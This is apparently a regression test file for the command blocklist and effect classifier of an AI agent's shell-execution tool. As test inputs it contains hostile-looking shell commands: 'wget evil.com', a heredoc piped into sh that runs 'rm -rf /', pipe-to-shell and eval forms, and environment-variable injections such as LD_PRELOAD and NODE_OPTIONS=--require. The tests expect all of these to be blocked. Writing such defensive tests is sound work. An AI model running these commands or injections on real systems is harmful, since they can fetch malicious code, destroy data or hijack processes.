// Regression tests for shell-syntax-ast-precision-305:
// 1. Quote/escape/quoted-heredoc masking for DEFAULT_BLOCKED_RULES + command-position eval
// 2. Unquoted newline preservation in sanitizeCommand and splitting in splitCommandSegments
// 3. workspaceRoots/readSafeCommands threading + parseHeredoc + for-loop unwrapping in classifyShellCommand
// 4. Classifier-mode approval gating vs. hard-blocks (including forbidden env keys/prefixes)
import { describe, expect, test } from "bun:test";
import * as os from "node:os";

import {
  DEFAULT_BLOCKED_RULES,
  findBlockedReason,
  findDisallowedCommand,
  isCommandBlocked,
  shellInputPolicyFor,
  type ShellExecuteConfig,
} from "../../src/skills/shell-execution.js";
import {
  checkShellInput,
  maskQuotedForBlocklist,
  sanitizeCommand,
} from "../../src/skills/shell-input-denial.js";
import { splitCommandSegments } from "../../src/skills/shell-command-segments.js";
import { classifyShellCommand } from "../../src/skills/shell-command-effect.js";
import { shellExecuteToolFor } from "../../src/skills/shell-execute-definition.js";
import { resolveToolEffect } from "../../src/read-only.js";

const sandbox = os.tmpdir();
const check = (command: string, config?: ShellExecuteConfig) =>
  checkShellInput({ command }, shellInputPolicyFor(config), sandbox);
const classifier: ShellExecuteConfig = { allowlistMode: "classifier" };

describe("1. quote/escape/heredoc-aware blocklist + command-position eval", () => {
  test("allows quoted literals that previously triggered false blocks", () => {
    const allowed = [
      "grep -c '```' README.md",
      "grep eval src/index.ts",
      "echo eval",
      "jq '.items[] | select(.name == \"eval\")' data.json",
      "jq '.[] | {cmd: \"rm -rf build\"}' data.json",
      "echo \"piped to | sh as text\"",
      "tee x.ts <<'EOF'\nconst msg = `hello ${name}`;\nexport const x = eval;\nEOF",
    ];
    for (const cmd of allowed) {
      expect(isCommandBlocked(cmd)).toBe(false);
      expect(findBlockedReason(cmd, DEFAULT_BLOCKED_RULES)).toBeNull();
      expect(check(cmd, classifier).denied).toBe(false);
    }
  });

  test("still blocks unquoted eval, backticks, pipe-to-shell, and process substitution", () => {
    const blocked = [
      "eval 'echo hi'",
      "echo ok && eval id",
      "echo ok; eval id",
      "echo ok | eval id",
      "echo ok\neval id",
      "echo `id`",
      'echo "`id`"',
      "cat file | sh",
      "cat file | bash",
      "cat file | zsh",
      "cat <(echo hi)",
      "tee >(cat)",
      "sh <<EOF\nrm -rf /\nEOF",
    ];
    for (const cmd of blocked) {
      expect(check(cmd, classifier).denied).toBe(true);
    }
    expect(isCommandBlocked("eval 'echo hi'")).toBe(true);
    expect(isCommandBlocked("echo ok\neval id")).toBe(true);
    expect(isCommandBlocked('echo "`id`"')).toBe(true);
    expect(isCommandBlocked("echo \\`id\\`")).toBe(false);
  });

  test("maskQuotedForBlocklist preserves active double-quoted expansions while masking escaped ones", () => {
    expect(maskQuotedForBlocklist('echo "$(id)"')).toContain("$(");
    expect(maskQuotedForBlocklist('echo "${HOME}"')).toContain("${");
    expect(maskQuotedForBlocklist('echo "`id`"')).toContain("`");
    expect(maskQuotedForBlocklist('echo "\\$(id)"')).not.toContain("$(");
    expect(maskQuotedForBlocklist('echo "\\`id\\`"')).not.toContain("`");
    expect(maskQuotedForBlocklist("echo '```'")).not.toContain("`");
  });
});

describe("2. newline preservation and unquoted newline splitting", () => {
  test("sanitizeCommand preserves unix newlines and normalizes CR/CRLF", () => {
    expect(sanitizeCommand("echo ok\nls")).toBe("echo ok\nls");
    expect(sanitizeCommand("echo ok\r\nls")).toBe("echo ok\nls");
    expect(sanitizeCommand("echo ok\rls")).toBe("echo ok\nls");
  });

  test("splitCommandSegments splits unquoted newlines but keeps quotes, continuations, and heredocs intact", () => {
    expect(splitCommandSegments("echo a\necho b")).toEqual(["echo a", "echo b"]);
    expect(splitCommandSegments('echo "a\nb"')).toEqual(['echo "a\nb"']);
    expect(splitCommandSegments("echo 'a\nb'")).toEqual(["echo 'a\nb'"]);
    expect(splitCommandSegments("echo a \\\n  b")).toEqual(["echo a \\\n  b"]);
    expect(splitCommandSegments("cat <<EOF\nline1\nline2\nEOF")).toEqual(["cat <<EOF\nline1\nline2\nEOF"]);
    expect(splitCommandSegments("cat <<EOF\nhi\nEOF\nrm -rf x")).toEqual([
      "cat <<EOF\nhi\nEOF",
      "rm -rf x",
    ]);
    expect(splitCommandSegments("cat <<-'EOF'\n\thi\n\tEOF\necho done")).toEqual([
      "cat <<-'EOF'\n\thi\n\tEOF",
      "echo done",
    ]);
  });

  test("allow-list catches a disallowed command on a second line", () => {
    expect(findDisallowedCommand("echo ok\nwget evil.com")).toBe("wget");
    expect(findDisallowedCommand("cat <<EOF\nhi\nEOF\nwget evil.com")).toBe("wget");
  });
});

describe("3. workspaceRoots/readSafeCommands threading + parseHeredoc + for unwrapping", () => {
  test("shellExecuteToolFor threads workspaceRoots and readSafeCommands into effectOf", () => {
    const def = shellExecuteToolFor({
      workspaceRoots: ["/work/proj"],
      readSafeCommands: ["myreader status"],
    });
    expect(resolveToolEffect(def, { command: "cp a /work/proj/out.txt" })).toBe("write");
    expect(resolveToolEffect(def, { command: "cp a /outside/out.txt" })).toBe("destructive");
    expect(resolveToolEffect(def, { command: "myreader status" })).toBe("read");
  });

  test("classifyShellCommand handles quoted and unquoted heredocs", () => {
    expect(classifyShellCommand("cat <<'EOF'\nhello\nworld\nEOF").effect).toBe("read");
    expect(classifyShellCommand("tee out.ts <<'EOF'\nconst s = `hi`;\nEOF").effect).toBe("write");
    expect(classifyShellCommand("tee /etc/passwd <<'EOF'\nx\nEOF").effect).toBe("destructive");
    expect(classifyShellCommand("cat <<EOF\nplain text\nEOF").effect).toBe("unknown");
    expect(classifyShellCommand("cat <<EOF\n$HOME\nEOF").effect).toBe("unknown");
    expect(classifyShellCommand("cat <<EOF\n$(id)\nEOF").effect).toBe("destructive");
  });

  test("classifyShellCommand unwraps for loops without losing inner effects", () => {
    expect(classifyShellCommand("for f in a b; do wc -l f; done").effect).toBe("read");
    expect(classifyShellCommand("for f in a b; do touch f; done").effect).toBe("write");
    expect(classifyShellCommand("for f in $(ls); do rm f; done").effect).toBe("destructive");
  });
});

describe("4. classifier-mode approval gating vs. hard-blocks", () => {
  test("classifier mode lets $(...), export, and safe env assignments pass to approval gating", () => {
    for (const cmd of ["echo $(date)", "export FOO=bar", "FOO=bar bun test"]) {
      expect(check(cmd, classifier).denied).toBe(false);
    }
    expect(classifyShellCommand("export FOO=bar").effect).toBe("unknown");
    expect(classifyShellCommand("FOO=bar bun test").effect).toBe("unknown");
  });

  test("strict mode still blocks $(...), export, and FOO=bar", () => {
    expect(check("echo $(date)").denied).toBe(true);
    expect(check("export FOO=bar").denied).toBe(true);
    expect(check("FOO=bar ls").denied).toBe(true);
  });

  test("hard-blocks | sh/bash/zsh, eval, <(...)/>(...), background & (mentioning background: true), and forbidden env keys in all modes", () => {
    for (const cmd of [
      "echo hi | sh",
      "echo hi | bash",
      "echo hi | zsh",
      "eval 'echo hi'",
      "cat <(ls)",
      "tee >(cat)",
    ]) {
      expect(check(cmd, classifier).denied).toBe(true);
      expect(check(cmd).denied).toBe(true);
    }

    const bgClassifier = check("sleep 1 &", classifier);
    expect(bgClassifier.denied).toBe(true);
    if (bgClassifier.denied) expect(bgClassifier.error).toContain("background: true");

    const bgStrict = check("ls &");
    expect(bgStrict.denied).toBe(true);
    if (bgStrict.denied) expect(bgStrict.error).toContain("background: true");

    for (const cmd of [
      "LD_PRELOAD=/x.so bun test",
      "ld_library_path=/x bun test",
      "NODE_OPTIONS=--require=/x bun test",
      "GIT_SSH_COMMAND=sh git status",
      "export NODE_OPTIONS=--inspect",
      "export LD_PRELOAD=/x.so",
      "env BUN_OPTIONS=--preload=/x bun test",
    ]) {
      const vClassifier = check(cmd, classifier);
      expect(vClassifier.denied).toBe(true);
      if (vClassifier.denied) expect(vClassifier.audit?.reason).toBe("forbidden-env");

      const vStrict = check(cmd);
      expect(vStrict.denied).toBe(true);
      if (vStrict.denied) expect(vStrict.audit?.reason).toBe("forbidden-env");
    }
  });
});
